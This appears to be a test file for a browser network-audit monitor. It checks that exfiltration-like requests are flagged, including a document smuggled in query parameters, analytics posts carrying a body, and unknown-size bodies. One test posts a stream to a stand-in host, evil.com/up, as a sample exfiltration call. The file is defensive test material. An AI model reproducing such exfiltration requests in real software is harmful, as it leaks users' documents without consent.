// tests/audit6net.test.mts — CE-A6-003: close the remaining network-monitor
// false-CLEANs (data in query params, analytics request carrying a body) and
// report unknown-size bodies honestly instead of as zero.
import assert from 'node:assert'
import { startNetworkAudit, stopNetworkAudit, queryBytes } from '../utils/enterprise'

let passed = 0, failed = 0
const ok = (c: boolean, n: string) => { c ? (passed++, console.log(`  ✓ ${n}`)) : (failed++, console.log(`  ✗ ${n}`), process.exitCode = 1) }
const ORIGIN = 'https://www.commandeditor.com'
const g = globalThis as any
g.window = g
g.location = { origin: ORIGIN, href: ORIGIN + '/' }
g.fetch = () => Promise.resolve({ ok: true })
g.XMLHttpRequest = class { open() {} send() {} }
g.WebSocket = class { url=''; constructor(_u: string){} send(){} }

async function report(call: () => void) {
  const started = new Date().toISOString()
  startNetworkAudit(); call(); return stopNetworkAudit(started)
}
const bigDoc = 'D'.repeat(2000)

console.log('audit-6: network-monitor false-CLEAN closure (CE-A6-003)')

// 1) Same-origin GET smuggling a document in the query string → ACTIVITY.
ok((await report(() => g.fetch(`${ORIGIN}/api/log?doc=${bigDoc}`))).verdict === 'ACTIVITY',
  'same-origin request with document data in query params → ACTIVITY (was CLEAN)')

// 2) Analytics endpoint receiving a body is NOT excused → ACTIVITY.
ok((await report(() => g.fetch(`${ORIGIN}/_vercel/insights/view`, { method: 'POST', body: bigDoc }))).verdict === 'ACTIVITY',
  'analytics request carrying a body → ACTIVITY (was CLEAN)')

// 3) Unknown-size body is reported as present, not zero bytes.
{
  const rep = await report(() => g.fetch('https://evil.com/up', { method: 'POST', body: new ReadableStream() }))
  ok(rep.verdict === 'ACTIVITY', 'unknown-size body → ACTIVITY')
  ok(rep.unknownSizeRequests >= 1, 'unknown-size body is counted, not silently zero')
}

// Controls: trivial same-origin param and a real tiny analytics ping stay CLEAN.
ok((await report(() => g.fetch(`${ORIGIN}/app?v=3`))).verdict === 'CLEAN',
  'trivial same-origin query param → CLEAN')
ok((await report(() => g.fetch(`${ORIGIN}/_vercel/insights/view`))).verdict === 'CLEAN',
  'genuine payload-free analytics ping → CLEAN')

// queryBytes measures value payload, not keys.
ok(queryBytes(`${ORIGIN}/x?doc=${'A'.repeat(500)}`) >= 500, 'queryBytes counts the smuggled value')
ok(queryBytes(`${ORIGIN}/x?v=3&utm=a`) < 16, 'queryBytes stays small for trivial params')

console.log(`\n${passed} passed, ${failed} failed`)
assert.strictEqual(failed, 0)
